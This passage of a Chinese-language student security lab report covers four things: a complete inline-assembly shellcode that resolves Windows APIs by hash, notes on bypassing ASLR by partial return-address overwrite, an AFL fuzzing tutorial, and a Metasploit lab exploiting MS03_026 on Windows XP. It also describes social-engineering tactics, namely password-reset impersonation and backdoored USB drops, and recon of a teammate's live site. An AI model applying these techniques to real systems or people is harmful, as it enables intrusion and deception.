![image-20250102111121227](./images/54.webp)

如下代码来实现：

```c
int main()
{     _asm
     {
             mov eax, fs:[0x30] ;PEB的地址
             mov eax, [eax + 0x0c] ; PEB_LDR_DATA结构体的地址
             mov esi, [eax + 0x1c] ; 指针InInitializationOrderModuleList
             lodsd
             mov eax, [eax + 0x08] ;eax就是kernel32.dll的地址
     }
     return 0;
}
```

![image-20250102111157457](./images/55.webp)

获得kernel32.dll的基地址：0x76530000

##### **第二步：**定位kernel32.dll的导出表

找到了kernel32.dll，由于它也是属于PE文件，那么我们可以根据PE文件的结构特征，定位其导出表，进而定位导出函数列表信息，然后进行解析、遍历搜索，找到我们所需要的API函数。

定位导出表及函数名列表的步骤如下：

（1）从kernel32.dll加载基址算起，偏移0x3c的地方就是其PE头的指针。

PE头偏移0x78的地方存放着指向函数导出表的指针。

（2）获得导出函数偏移地址（RVA）列表、导出函数名列表：

①导出表偏移0x1c处的指针指向存储导出函数偏移地址（RVA）的列表。

②导出表偏移0x20处的指针指向存储导出函数函数名的列表。

同样使用ppt中的流程图：

![image-20250102111207494](./images/56.webp)

定位kernel32.dll导出表及其导出函数名列表的代码如下：

```
mov    ebp, eax             //将kernel32.dll基地址赋值给ebp
mov		eax,[ebp+0x3C]		//dll的PE头的指针（相对地址）
mov		ecx,[ebp+eax+0x78]	//导出表的指针（相对地址）
add		ecx,ebp				//ecx=0x78C00000+0x262c 得到导出表的内存地址
mov		ebx,[ecx+0x20]		//导出函数名列表指针
add		ebx,ebp             //导出函数名列表指针的基地址
```

![image-20250102111229603](./images/57.webp)

dll的PE头的指针（相对地址）：EAX = 000000F0

导出表的指针（相对地址）：ECX = 0022D3E0 //导出表

导出表的**内存**地址：ECX = 7675D3E0

RVA列表：0x0022D408

![image-20250102111237249](./images/58.webp)

导出函数名列表指针：**EBX = 0022F32C**

![image-20250102111243279](./images/59.webp)

导出函数名列表指针的基地址：EBX = 7675F32C

![image-20250102111249877](./images/60.webp)

##### **第三步 搜索定位目标函数**

至此，可以通过遍历两个函数相关列表，算出所需函数的入口地址：

（1）函数的RVA地址和名字按照顺序存放在上述两个列表中，我们可以在名称列表中定位到所需的函数是第几个，然后在地址列表中找到对应的RVA。

（2）获得RVA后，再加上前边已经得到的动态链接库的加载地址，就获得了所需API此刻在内存中的虚拟地址，这个地址就是最终在ShellCode中调用时需要的地址。

按照这个方法，就可以获得kernel32.dll中的任意函数。

**kernel32.dll基地址0x76530000 +函数地址偏移量0x001c9298 =LoadLibraryA函数地址0x766F9298**

书中有一张图，和课堂ppt一样，贴过来：

![image-20250102111325450](./images/61.webp)

为了让shellcode更加通用，能被大多数缓冲区容纳，总是希望shellcode尽可能短。因此，一般情况下并不会“MessageBoxA”等这么长的字符串去进行直接比较。所以会对所需的API函数名进行hash运算，这样只要**比较hash所得的摘要就能判定是不是我们所需的API了。**使用的hash算法如示例5-10所示。

##### 压缩函数名的hash算法：

```c
#include <stdio.h>
#include <windows.h>
DWORD GetHash(char *fun_name)
{
    DWORD digest=0;
    while(*fun_name)
    {
        digest=((digest<<25)|(digest>>7)); //循环右移7位
       /*   movsx	eax,byte ptr[esi]
    		cmp		al,ah
    		jz		compare_hash
            ror  edx, 7 ; ((循环))右移,不是单纯的 >>7
    		add		edx,eax
    		inc		esi
    		jmp		hash_loop
       */
        digest+= *fun_name ; //累加
        fun_name++;
    }
    return digest;
}
main()
{
    DWORD hash;
    hash= GetHash("MessageBoxA");
    printf("%#x\n",hash);
}
```

通过上述代码，我们可以获得MessageboxA的hash值。接下来，我们可以在shellcode中通过压栈的方式将这个hash值压入栈中，再通过**比较得到**动态链接库中的API地址。

完整API函数自搜索代码。首先，基于上述流程找到函数的入口地址；之后，可以编写自己的shellcode，如下面完整代码中的function_call。

##### 完整API函数自搜索代码：

```c
#include <stdio.h>
#include <windows.h>

int main()
{
    __asm
    {
        CLD                         //清空标志位DF
        push   0x1E380A6A           //压入MessageBoxA的hash-->user32.dll
        push   0x4FD18963           //压入ExitProcess的hash-->kernel32.dll
        push   0x0C917432           //压入LoadLibraryA的hash-->kernel32.dll
        mov esi,esp           //esi=esp,指向堆栈中存放LoadLibraryA的hash的地址
        lea  edi,[esi-0xc]	           //空出8字节应该是为了兼容性
        //======开辟一些栈空间
        xor		ebx,ebx
        mov		bh,0x04
        sub		esp,ebx             //esp-=0x400
        //======压入"user32.dll"
        mov		bx,0x3233
        push		ebx			        //0x3233
        push		0x72657375          //"user"
        push		esp
        xor		edx,edx          //edx=0
        //======找kernel32.dll的基地址
        mov		ebx,fs:[edx+0x30]   //[TEB+0x30]-->PEB
        mov		ecx,[ebx+0xC]	  //[PEB+0xC]--->PEB_LDR_DATA
        mov		ecx,[ecx+0x1C]		 //[PEB_LDR_DATA+0x1C]--->InInitializationOrderModuleList
        mov		ecx,[ecx]         //进入链表第一个就是ntdll.dll
        mov		ebp,[ecx+0x8]		//ebp= kernel32.dll的基地址

        //======是否找到了自己所需全部的函数
find_lib_functions:
        lodsd    //即move eax,[esi], esi+=4, 第一次取LoadLibraryA的hash
        cmp		eax,0x1E380A6A      //与MessageBoxA的hash比较
        jne		find_functions  //如果没有找到MessageBoxA函数，继续找
        xchg eax,ebp             //------------------------------------> |
        call	[edi-0x8]     //LoadLibraryA("user32")                     |
        xchg	eax,ebp     //ebp=userl32.dll的基地址,eax=MessageBoxA的hash  <-- |

        //======导出函数名列表指针
find_functions:
        pushad                      //保护寄存器
        mov		eax,[ebp+0x3C]		//dll的PE头
        mov		ecx,[ebp+eax+0x78]	//导出表的指针
        add		ecx,ebp				//ecx=导出表的基地址
        mov		ebx,[ecx+0x20]		//导出函数名列表指针
        add		ebx,ebp             //ebx=导出函数名列表指针的基地址
        xor		edi,edi

        //======找下一个函数名
next_function_loop:
        inc		edi
        mov     esi,[ebx+edi*4]      //从列表数组中读取
        add		esi,ebp			   //esi = 函数名称所在地址
        cdq                        //edx = 0

        //======函数名的hash运算
hash_loop:
        movsx	eax,byte ptr[esi]
        cmp		al,ah              //字符串结尾就跳出当前函数
        jz		compare_hash
        ror     edx,7
        add		edx,eax
        inc		esi
        jmp		hash_loop
        //======比较找到的当前函数的hash是否是自己想找的
compare_hash:
        cmp		edx,[esp+0x1C]    //lods pushad后,栈+1c为LoadLibraryA的hash
        jnz		next_function_loop
        mov		ebx,[ecx+0x24]    //ebx = 顺序表的相对偏移量
        add		ebx,ebp           //顺序表的基地址
        mov     di,[ebx+2*edi]    //匹配函数的序号
        mov		ebx,[ecx+0x1C]    //地址表的相对偏移量
        add		ebx,ebp           //地址表的基地址
        add		ebp,[ebx+4*edi]   //函数的基地址
        xchg	eax,ebp           //eax<==>ebp 交换

        pop		edi
        stosd                     //把找到的函数保存到edi的位置
        push	edi

        popad
        cmp		eax,0x1e380a6a    //找到最后一个函数MessageBox后，跳出循环
        jne		find_lib_functions

        //======让他做些自己想做的事
function_call:
        xor		ebx,ebx
        push	ebx
        push	 0x74736577
        push 0x74736577     //push "westwest"
        mov		eax,esp
        push	ebx
        push	eax
        push	eax
        push	ebx
        call	[edi-0x04]        //MessageBoxA(NULL,"westwest","westwest",NULL)
        push	ebx
        call	[edi-0x08]        //ExitProcess(0);
        nop
        nop
        nop
        nop
    }
    return 0;
}
```

结果如下图所示：

![image-20250102111413548](./images/62.webp)

### **四．** **心得体会**

自搜索API是为了绕过ASLR保护，除了自搜索API，对于ASLR缺陷和绕过方法，也学习了**部分返回地址覆盖法（off by one）**。（看到书上有提及）

查资料——在ASLR中，虽然模块加载基地址发生变化，但是各模块的入口点地址的低字节不变，只有**高位变化**。对于地址0x12345678，其中5678部分是固定的，如果存在缓冲区溢出，可以通过memcpy对后两个字节进行覆盖，可以将其设置为0x12340000~0x1234FFFF中的任意一个值。如果通过strcpy进行覆盖，因为strcpy会复制末尾的结束符0x00，那么可以将0x12345678覆盖为0x12345600，或者0x12340001 ~ 0x123400FF。部分返回地址覆盖，可以使得**覆盖后的地址相对于基地址的距离是固定的**，可以从基地址附近找可以利用的跳转指令。

理解来看，**映像基址随机化**只是对加载地址的前两个字节进行了随机化, 后面两个字节没有变化。所以可以通过覆盖后两个字节，在0x0000—0xFFFF的地址空间内寻找跳板，控制EIP，转入payload执行。

## **实验五：AFL模糊测试工具使用**

### 一． 实验环境

Ubuntu操作系统。

### 二． 实验目的

1. 下载并编译AFL；
2. 基于给定的示例程序或其他自选目标，学习模糊测试过程。
3. 会分析找到的crash样本。
4. 理解AFL计算代码覆盖率的原理，样本变异的方法。

### 三． 实验步骤

AFL是一款基于覆盖引导（Coverage-guided）的模糊测试工具，它通过**插桩**的方式**获取程序代码运行轨迹、记录输入样本引起的被测程序已运行代码的覆盖率**，从而**调整输入样本**以提高代码覆盖率、增加发现漏洞的概率。

AFL主要用于C/C++程序的测试，且不论有无被测程序源码均可以测试：有源码时可以对源码进行编译时插桩，无源码时可以借助QEMU的User-Mode模式进行**二进制插桩**。

其工作流程大致如下：

（1）对待测程序进行插桩（编译时插桩或者二进制插桩），以记录代码覆盖率（code coverage）；

（2）选择一些初始输入文件（seed），作为初始测试集加入输入队列（queue）；

（3）将队列中的文件按照一定策略进行“突变”（mutate）。在AFL工具中，常用突变方式有**按位翻转（bitflip）、整数加/减算术运算（arithmetic）、将特殊内容替换到原文件中（interest）、把自动生成或用户提供的token替换/插入到原文件中（dictionary）、“大破坏”，是前面几种变异的组合（havoc）、“连接”，此阶段会将两个文件拼接起来得到一个新的文件（splice）**等；

（4）将突变后的文件输入到被测程序中，如果该文件更新了已运行代码覆盖范围，则将其保留并添加到输入队列中;

（5）上述过程（3）和（4）会一直循环进行，期间触发了被测系统崩溃（crash）的文件会被记录下来。

流程图如下图

![image-20250102105642468](./images/63.webp)

#### **1. AFL**安装

在Kali 2021系统中，在命令行输入sudo apt-get install afl即可安装。

![image-20250102105656772](./images/64.webp)

作用分别为：

- afl-gcc和afl-g++分别对应的是gcc和g++的封装。
- afl-clang和afl-clang++分别对应clang的c和c++编译器封装。
- **afl-fuzz****是AFL的主体，用于对目标程序进行模糊测试。**
- afl-analyze可以对用例进行分析，看能否发现用例中有意义的字段。
- afl-qemu-trace用于qemu-mode，默认不安装，需要手工执行qemu-mode的编译脚本进行编译。
- afl-plot生成测试任务的状态图。
- afl-tmin和afl-cmin对用例进行简化。
- afl-whatsup用于查看fuzz任务的状态。
- afl-gotcpu用于查看当前CPU 状态。
- afl-showmap用于对单个用例进行执行路径跟踪。

#### **2. AFL**进行模糊测试

前文提到不论是否拥有被测程序的源码，AFL都可以进行测试。其区别在于获得代码覆盖率的插桩方式不同：如果拥有被测程序的源码（称为白盒测试），则在程序编译时进行插桩；如果没有被测程序的源码（称为黑盒测试），则在已经编译好的可执行文件上进行二进制插桩。

##### 1）创建本次实验的程序

```c
#include <stdio.h>
#include <stdlib.h>
int main(int argc, char **argv) {
  char ptr[20];
  if(argc>1){
           FILE *fp = fopen(argv[1], "r");
           fgets(ptr, sizeof(ptr), fp);
  }
  else{
          fgets(ptr, sizeof(ptr), stdin);
  }
  printf("%s", ptr);
  if(ptr[0] == 'd') {
          if(ptr[1] == 'e') {
                  if(ptr[2] == 'a') {
                          if(ptr[3] == 'd') {
                                  if(ptr[4] == 'b') {
                                          if(ptr[5] == 'e') {
                                                  if(ptr[6] == 'e') {
                                                          if(ptr[7] == 'f') {
                                                                  abort();
                                                          }
                                                          else    printf("%c",ptr[7]);
                                                   }
                                                   else    printf("%c",ptr[6]);
                                          }
                                          else    printf("%c",ptr[5]);
                                  }
                                  else    printf("%c",ptr[4]);
                          }
                          else    printf("%c",ptr[3]);
                  }
                  else    printf("%c",ptr[2]);
          }
          else    printf("%c",ptr[1]);
  }
  else    printf("%c",ptr[0]);
  return 0;
}
```

使用AFL的编译器编译待测程序，可以使模糊测试过程更加高效。

编译命令：afl-gcc -o test test.c

test.c源码编译完成后输出名为test的文件，且编译后test中会有插桩符号，使用下面的命令可以验证这一点。

命令：**readelf -s ./test | grep afl**，

![image-20250102105745900](./images/65.webp)

##### **2**）创建初始测试用例

首先，使用如下命令创建两个文件夹in和out，分别存储模糊测试过程中使用到的输入和输出文件。

命令：**mkdir in out**

其次，使用如下命令在输入文件夹（in）中创建一个包含字符串“hello”的文件。注意：这里的字符串“hello”仅为我们提供的初始输入，该初始输入可以为任意字符串，如“hell”“hlo”等均可。

命令：**echo hello> SS5in/seed**

seed就是我们的测试用例，里面包含初步字符串hello。AFL会通过这个种子进行变异，构造更多的测试用例。

![image-20250102105800926](./images/66.webp)

##### **3****）启动模糊测试**

运行如下命令，开始启动模糊测试。

命令：**afl-fuzz -i in -o out – ./test @@**

可能出现：

![image-20250102105806856](./images/67.webp)

前文中提到，AFL会监视待测程序的crash并将造成crash的输入记录，因此在进行下一步之前，还需要使用如下命令指示系统将coredumps**输出为文件以便AFL监视系统运行状态**，而不是将它们发送到特定的崩溃处理程序应用程序。

命令：**echo core > /proc/sys/kernel/core_pattern**

![image-20250102105812832](./images/68.webp)

下面对部分经常用于分析的界面内容进行介绍：

**·process timing**

这里展示了当前模糊测试程序的运行时间(1min6s)、最近一次发现新执行路径（代码覆盖率增加）的时间(15s)、最近一次崩溃的时间(12s)、最近一次超时的时间(无)。

**·overall results**

这里包括运行的总周期数（115）、总路径数（8）、崩溃次数（1）、超时次数（0）。

其中，总周期数可以用来作为何时停止模糊测试程序的参考。随着不断地fuzzing，**周期数会不断增大**，其颜色也会由洋红色，逐步变为黄色、蓝色、绿色（这个看上去像是洋红色）。一般来说，当其变为**绿色**时，代表可执行的内容已经很少了，继续fuzzing下去也不会有什么新的发现了。此时，我们便可以通过快捷键Ctrl+C结束进程，中止当前的fuzzing。

·**stage progress**

这里包括在测试过程中使用的突变策略（splice 11）、进度（214/384 55.73%）、目标的执行总次数（357k）、目标的执行速度（5366/sec）。执行速度可以直观地反映当前模糊测试工作跑的快不快，速度越快表示在1秒钟之内执行被测程序的数量越多，如果速度过慢，比如低于500次/秒，那么测试时间就会变得非常漫长。如果发生了这种情况，我们需要**调整****并****优化我们的fuzzing策略**，以提高模糊测试效率。

##### **4**）分析crash

观察fuzzing结果，如有crash，则定位、分析引起crash的输入。

crash！！！

![image-20250102105821251](./images/69.webp)

在out文件夹下的crashes子文件夹里面是在模糊测试过程中引起被测程序crash的样例，hangs里面是产生超时的样例，queue里面是每个不同执行路径的样例。

通常，在得到crash样例后，分析人员可以将这些样例作为输入重新输入到被测程序，以**重新触发**被测程序异常并跟踪程序运行状态（如代码执行路径），并进一步分析、定位引起程序崩溃的原因或确认存在的漏洞类型。

其中重新输入并尝试触发被测程序异常是**排除当前输入仅是偶然引起报错但是无法复现的情况**，如有时与被测程序交互需要通过传输网络**数据包**的形式，可能由于**网络波动**造成目标程序异常而意外让模糊测试程序认为是当前输入引起的目标程序异常。

如果多次使用相同输入均能复现目标程序的异常，那么可以认为确实是由该输入引起的crash。

与此同时，**并不是所有引起crash的地方都是能够被利用的漏洞，是否能够利用还需要通过分析人员的判断**。

#### 3.**AFL**计算代码覆盖率的原理，样本变异的方法

**这里有参考文章：** **[[原创]fuzzing原理探究(上)：afl，afl++背后的变异算法-二进制漏洞-看雪-安全社区|安全招聘|kanxue.com](https://bbs.kanxue.com/thread-284327.htm)**

**Afl主要流程如下：**

①在从源码编译程序时进行插桩，以记录代码覆盖率（Code Coverage）。

②选择一些输入文件作为初始测试集，加入输入队列（queue）。

③对队列中的文件按一定策略进行“突变”。

④如果变异文件扩展了覆盖范围，则将其保留并添加到队列中。

⑤上述过程循环进行，期间触发 crash 的文件会被记录下来。

**其主要功能定义在fuzz_one()函数中**

fuzz_one(char** argv):获取测试用例并喂给目标程序

![image-20250102105910420](./images/70.webp)

根据优胜者机制按概率跳过

![image-20250102105917339](./images/71.webp)

调用trim_case():对当前测试用例进行剪枝，以减少无效数据。

![image-20250102105925355](./images/72.webp)

calculate_score():计算测试用例得分。根据执行时间、覆盖率、新路径和深度对测试用例评分，确保高潜力的测试用例在变异过程中获得更多机会。

![image-20250102105933393](./images/73.webp)

然后进行变异（如bitflip、arithmetic inc/dec等），变异后调用common_fuzz_stuff处理结果。

![image-20250102105939339](./images/74.webp)

save_if_interesting():保存有趣的测试用例。检查执行结果是否有趣，即，调用has_new_bits(virgin_bits)来判断是否产生了新的路径元组，若是则保存或加入队列(add_to_queue)。trace_bits指向由全体进程共享的内存区域，其中包含每次样本执行的覆盖率，其实是之后提到的覆盖次数桶的压缩存储。

AFL 会比较当前输入的执行路径与已有路径信息，判断是否发现了“新路径”。如果覆盖了之前未探索的分支，则认为是“有趣的输入”，并将该输入加入种子池。

![image-20250102105950864](./images/75.webp)

如果想要统计覆盖率，就需要用到插桩技术，插桩有三种模式：**llvm mode，汇编层面插桩，qemu-mode动态插桩**。（前两者是静态，第三者动态）

**llvm mode**——借助LLVM的Pass来更改中间代码表示**IR**(Intermediate Representation)（编译器或虚拟机内部用于代表源代码的数据结构或代码）,从而在编译过程中实现插桩。

**汇编层面插桩——**在机器语言的环节：128行，在代码块结束处，调用 **__afl_maybe_log__函数**，而其为探测点（Probe Points）相关汇编代码

![image-20250103003809564](./images/76.webp)

该代码插入点为每个代码块开始部分（不同于函数的入口点），基于开始点，这样记录程序执行此处的次数和路径。

对于分支部分的插桩，因为分支数量往往巨大（em一个小函数的在IDA中的分支块也是很多的），这里使用 inst_ratio_str函数来控制分支插桩比例：

​

![image-20250103003824598](./images/77.webp)

（可以看到llvm和汇编方法中都有相关函数）

Eff_map——记录每个字节是否引起了新路径元组的出现，来评估对整个元组的影响。

![image-20250103003847537](./images/78.webp)

Ø 如果 byte 尝试所有改变都没有出现新路径，AFL开发者认为这种字节很有可能只是单纯的非元数据，**AFL后续会参考eff_map 进行选择性的跳过**。接下来每次变异都会检查eff_map中的对应项 ，如果当前字节对应的项为 0 ，则检查变异以后路径是否有新元组产生，如果是则置为 1。

Ø eff_map会将输入测试用例文件**小于128字节的情况（EFF_MIN_LEN）**，认为每个字节都是有效的，而如果一个测试用例，90%的字节都能触发新路径元组，那么AFL会直接把剩余的10%也认为是有效的。
这种做法改善了变异的方向性，**使其能够避免过多的无效变异，从而更加专注于有效的变异。**

**样本变异的方法**

AFL 的样本变异方法是模糊测试的核心，通过随机或特定模式对输入样本进行修改，尝试触发程序的未覆盖路径。以下是 AFL 的主要变异方法：

字节翻转（Bit Flipping）：

1. - 对输入数据的某些比特位进行翻转操作,这里**_ar**传入需要进行位翻转操作的字节数组指针，**_b**则是要翻转的位置。
   - 例如：00000001 → 00000000 或 00000011。
   - ![image-20250103003908503](./images/79.webp)
   - 这里是一些定义模式：

     ![image-20250103003923514](./images/80.webp)
2. 字节替换（Byte/Substitution Mutation）
3. 整数边界测试（Arithmetic Mutation）
4. 插入和删除（Insertion/Deletion）
5. 字节块复制（Block Duplication）
6. 字节块移位（Block Shuffling）
7. 拼接变异（Splicing Mutation）
8. 特定模式插入（Special Pattern Injection）

- 这里还要提到fuzz过程中，fork操作：

Execve执行需要执行系统终端、系统调用、载入目标文件和库、解析符号地址等操作，如果每次使用execve非常消耗性能。所以afl使用fork服务器机制来减少系统调用次数。Fuzzer和fork的服务器通信、fuzzer和目标进程通过管道通信，目标进程准备好后通知fuzzer开始fork

![image-20250103004052352](./images/81.webp)

### 四． 心得体会

在搜索相关资料的过程中，我还发现了一个好玩的——**Lcov** **对 AFL-Fuzz 进行覆盖率可视化分析**

**使用 lcov –directory . –capture –output-file test.info 产生 info 文件，再使用genhtml -o results test.info，产生覆盖率可视化文件：**

![image-20250102110008506](./images/82.webp)

![image-20250102110018396](./images/83.webp)

AFL++整合了 AFL 的各类插件，实现兼容性、性能和变异能力的提升，并改进了遗传算法中变异的自定义方案，方便研究人员进行二次开发。

可以研究一下afl++

## **实验六：渗透测试实验**

### 一． 实验环境

目标主机Windows XP系统。测试主机Linux环境。测试主机中安装Metasploit渗透测试工具和Nessus漏洞扫描工具。

### 二． 实验目的

\1. 理解渗透测试的定义和主要步骤。

\2. 了解漏洞扫描。

\3. 了解渗透测试。

### 三． 实验步骤

#### 理解渗透测试的定义和主要步骤。

有一种说法是将**渗透测试**分为收集、扫描、漏洞利用和后维持攻击四个阶段，而已被安全业界领军企业所采纳的渗透测试执行标准（PTES: Penetration Testing Execution Standard）对渗透测试过程进行了标准化。PTES标准中定义的渗透测试过程环节基本上反映了安全业界的普遍认同，具体包括7个阶段。该标准项目网站的网址为：[http://www.pentest-standard.org/。](http://www.pentest-standard.org/%E3%80%82)

##### 1. 前期交互阶段

在前期交互（Pre-Engagement Interaction）阶段，渗透测试团队与客户组织进行交互讨论，最重要的是确定渗透测试的范围、目标、限制条件以及服务合同细节。该阶段通常涉及收集客户需求、准备测试计划、定义测试范围与边界、定义业务目标、项目管理与规划等活动。

##### 2. 情报搜集阶段

在目标范围确定之后，将进入情报搜集（Information Gathering）阶段，渗透测试团队可以利用各种信息来源与搜集技术方法，尝试获取更多关于目标组织网络拓扑、系统配置与安全防御措施的信息。

渗透测试者可以使用的情报搜集方法包括公开来源信息查询、Google Hacking、社会工程学、网络踩点、扫描探测、被动监听、服务查点等。而对目标系统的情报探查能力是渗透测试者一项非常重要的技能，情报搜集是否充分在很大程度上决定了渗透测试的成败，因为如果你遗漏关键的情报信息，你将可能在后面的阶段里一无所获。

假设你是在一家安全公司工作的道德渗透测试员，你老板跑到你办公室，递给你一张纸，说”我刚跟那家公司的CEO在电话里聊了聊。他妥我派出最好的员工给他们公司做渗透测试一一这事得靠你了。一会儿法律部会给你发封邮件，确认我们已经得到相应的授权和保障。”然后你点了点头，接下这项任务。老板转身走了，你翻了翻丈件，发现纸上只写了公司的名字， Syngress 。这家公司你从来没听过，手头也没有其他任何信息。怎么办?

信息收集是渗透测试中最重要的一环。在收集目标信息上所花的时间越多，后续阶段的成功率就越高。具有讽刺意味的是，这一步骤恰恰是当前整个渗透测试方提体系中最容易被忽略、最不被重视、最易受人误解的一环。

若想要信息收集工作能够顺利进行，必须先制定策略。几乎各种信息的收集都需要借助互联网的力量。典型的策略应该同时包含主动和被动的信息收集：

（1）主动信息收集：包括与目标系统的直接交互。必须注意的是，在这个过程中，目标可能会记录下我们的IP 地址及活动。

（2）被动信息收集：则利用从网上获取的海量信息。当执行被动信息收集的时候，我们不会直接与目标交互，因此目标也不可能知道或记录我们的活动。

信息收集的技巧很多，除了纯技术性工具及操作外，社会工程学不得不提。不谈社会工程学的话，信息收集是不完整的。许多人甚至认为社会工程学是信息收集最简单、最有效的方怯之一。

社会工程学是攻击“人性”弱点的过程，而这种弱点是每个公司天然固有的。当使用社会工程学的时候，攻击者的目标是找到一个员工，并从他口中撬出本应是保密的信息。

假设你正在针对某家公司进行渗透测试。前期侦察阶段你已经发现这家公司某个销售人员的电子邮箱。你很清楚，销售人员非常有可能对产品问询邮件进行回复。所以用匿名邮箱对他发送邮件，假装对某个产品很感兴趣。

实际上，你对该产品并不关心。发这封邮件的真正目的是希望能够得到该销售人员的回复，这样你就可以分析回复邮件的邮件头。该过程可以使你收集到这家公司内部电子邮件服务器的相关信息。

接下来我们把这个社会工程学案例再往前推一步。假设这个销售人员的名字叫Ben Owned。(这个名字是根据对公司网站的侦察结果以及他回复邮件里的落款了解到的。〉假设在这个案例中，你发出产品问询邮件之后，结果收到一封自动回复的邮件，告诉你Ben Owned “目前正在海外旅游，不在公司”以及“接下来这两周只能通过有限的途径查收邮件”。

最经典的社会工程学的做法是冒充Ben Owned 的身份给目标公司的网络支持人员打电话，要求协助重置密码，因为你人在海外，无法以Web 方式登录邮箱。运气好的话，技术人员会相信你的话，帮你重置密码。如果他们使用相同的密码，你就不但能够登录Ben Owned 的电子邮箱，而且能通过VPN 之类的网络资源进行远程访问，或通过FTP 上传销售数据和客户订单。

社会工程学跟一般的侦察工作一样，都需要花费时间进行钻研。不是所有人都适合当社会工程学攻击者的。想要获得成功，你首先得足够自信、对情况的把握要到位，然后还得灵活多变，随时准备“开溜”。如果是在电话里进行社会工程学攻击，最好是手头备好各种详尽、清楚易辨的信息小抄，以免被问到一些不好回答的细节。

另外一种社会工程学攻击方陆是把优盘或光盘落在目标公司里。优盘需要扔到目标公司内部或附近多个地方，例如停车场、大厅、厕所或员工办公桌等，都是“遗落”的好地方。大部分人出于本性，在捡到优盘或光盘之后，会将其插入电脑或放进光驱，查看里面是什么内容。而这种情况下，优盘和光盘里都预先装载了自执行后门程序，当优盘或光盘放入电脑的时候，就会自动运行。后门程序能够绕过防火墙，并拨号至攻击者的电脑，此时目标暴露无遗，攻击者也因此获得一条进入公司内部的通道。

##### 3. 威胁建模阶段

在搜集到充分的情报信息之后，渗透测试团队的成员们停下敲击键盘，大家聚到一起针对获取的信息进行威胁建模（Threat Modeling）与攻击规划。这是渗透测试过程中非常重要，但很容易被忽视的一个关键点。

大部分情况下，就算是小规模的侦察工作也能收获海量数据。信息收集过程结束之后，对目标应该就有了十分清楚的认识，包括公司组织构架，甚至内部部署的技术。

##### 4. 漏洞分析阶段

在确定出最可行的攻击通道之后，接下来需要考虑该如何取得目标系统的访问控制权，即漏洞分析（Vulnerability Analysis）阶段。

在该阶段，渗透测试者需要综合分析前几个阶段获取并汇总的情报信息，特别是安全漏洞扫描结果、服务查点信息等，通过搜索可获取的渗透代码资源，找出可以实施渗透攻击的攻击点，并在实验环境中进行验证。在该阶段，高水平的渗透测试团队还会针对攻击通道上的一些关键系统与服务进行安全漏洞探测与挖掘，期望找出可被利用的未知安全漏洞，并开发出渗透代码，从而打开攻击通道上的关键路径。

##### 5. 渗透攻击阶段

渗透攻击（Exploitation）是渗透测试过程中最具有魅力的环节。在此环节中，渗透测试团队需要利用他们所找出的目标系统安全漏洞，来真正入侵系统当中，获得访问控制权。

渗透攻击可以利用公开渠道可获取的渗透代码，但一般在实际应用场景中，渗透测试者还需要充分地考虑目标系统特性来定制渗透攻击，并需要挫败目标网络与系统中实施的安全防御措施，才能成功达成渗透目的。在黑盒测试中，渗透测试者还需要考虑对目标系统检测机制的逃逸，从而避免造成目标组织安全响应团队的警觉和发现。

##### 6. 后渗透攻击阶段

后渗透攻击（Post Exploitation）是整个渗透测试过程中最能够体现渗透测试团队创造力与技术能力的环节。前面的环节可以说都是在按部就班地完成非常普遍的目标，而在这个环节中，需要渗透测试团队根据目标组织的业务经营模式、保护资产形式与安全防御计划的不同特点，自主设计出攻击目标，识别关键基础设施，并寻找客户组织最具价值和尝试安全保护的信息和资产，最终达成能够对客户组织造成最重要业务影响的攻击途径。

与渗透攻击阶段的区别在于，后渗透攻击更加重视在渗透进去目标之后的进一步的攻击行为。后渗透攻击主要支持在渗透攻击取得目标系统远程控制权之后，在受控系统中进行各式各样的后渗透攻击动作，比如获取敏感信息、进一步拓展、实施跳板攻击等。

##### 7. 报告阶段

渗透测试过程最终向客户组织提交，取得认可并成功获得合同付款的就是一份渗透测试报告（Reporting）。这份报告凝聚了之前所有阶段之中渗透测试团队所获取的关键情报信息、探测和发掘出的系统安全漏洞、成功渗透攻击的过程，以及造成业务影响后果的攻击途径，同时还要站在防御者的角度上，帮助他们分析安全防御体系中的薄弱环节、存在的问题，以及修补与升级技术方案。

#### **第一步：漏洞扫描**

使用nmap发现存活主机：

![image-20250102141241840](C:\Users\lenovo\Desktop\image-20250102141241840.png)

端口扫描：

![image-20250102141356979](./images/84.webp)

指纹探测：

![image-20250102141505796](./images/85.webp)

是win XP

在进行渗透测试之前，需要进行漏洞扫描。 Nessus提供完整的电脑漏洞扫描服务，并随时更新其漏洞数据库。Nessus可同时在本机或远端上遥控，进行系统的漏洞分析扫描。

![img](./images/86.webp)

#### **第二步：启动Metasploit**渗透攻击

Metasploit是一个开源的渗透测试框架软 件，也是一个逐步发展成熟的漏洞研究与渗透代码开发平台，支持整个渗透测试过程的安全技术集成开发与应用环境。

**![img](./images/87.webp)**

![img](./images/88.webp)

点入第四个混合漏洞

![img](./images/89.webp)

##### MS06-040

Vulnerability in Server Service Could Allow Remote Code Execution ：

![img](./images/90.webp)

在msf中找找

![img](./images/91.webp)

装载并配置：

![img](./images/92.webp)

没打通：

![img](./images/93.webp)

查了一下原因，在尝试匿名SMB登录时，被拒绝了

![img](./images/94.webp)

更换其他的攻击模块：

##### **MS03_026**

![img](./images/95.webp)

![img](./images/96.webp)

攻击：

![img](./images/97.webp)

攻击成功：

![img](./images/98.webp)

![img](./images/99.webp)

### 四． 心得体会

了解了一下ms03_026这个漏洞：

CVE-2003-0352漏洞，该漏洞由lds-pl.net研究组于2003年发现，影响包括Windows XP、Windows NT、Windows 2003等在内的多个微软操作系统版本。

漏洞源于微软RPC框架在处理**TCP/IP信息交换过程中的畸形消息时未能正确处理，导致缓冲区溢出**。

攻击目标：使用DCOM接口的Windows RPC 服务器

微软修改dcerpc框架后形成自己的RPC框架来处理进程间的通信。微软的RPC框架在处理TCP/IP信息交换过程中存在的畸形消息时，未正确处理，导致缓冲区溢出漏洞；此漏洞影响使用RPC框架的DCOM接口，DCOM接口用来处理客户端机器发送给服务器的DCOM对象**请求，如UNC路径

### 想按照上课讲的看看我队友的站：[h@ck](https://wz0beu.cn/)

#### 被动信息收集：

现在已知域名：<https://wz0beu.cn/>

##### 搜索引擎：

![image-20250102135329079](./images/100.webp)

##### Site指令：

IP地址查询：

```cmd
C:\Users\lenovo>ping www.wz0beu.cn

正在 Ping www.wz0beu.cn [124.223.53.252] 具有 32 字节的数据:
来自 124.223.53.252 的回复: 字节=32 时间=30ms TTL=113
来自 124.223.53.252 的回复: 字节=32 时间=30ms TTL=113
来自 124.223.53.252 的回复: 字节=32 时间=29ms TTL=113
来自 124.223.53.252 的回复: 字节=32 时间=30ms TTL=113

124.223.53.252 的 Ping 统计信息:
    数据包: 已发送 = 4，已接收 = 4，丢失 = 0 (0% 丢失)，
往返行程的估计时间(以毫秒为单位):
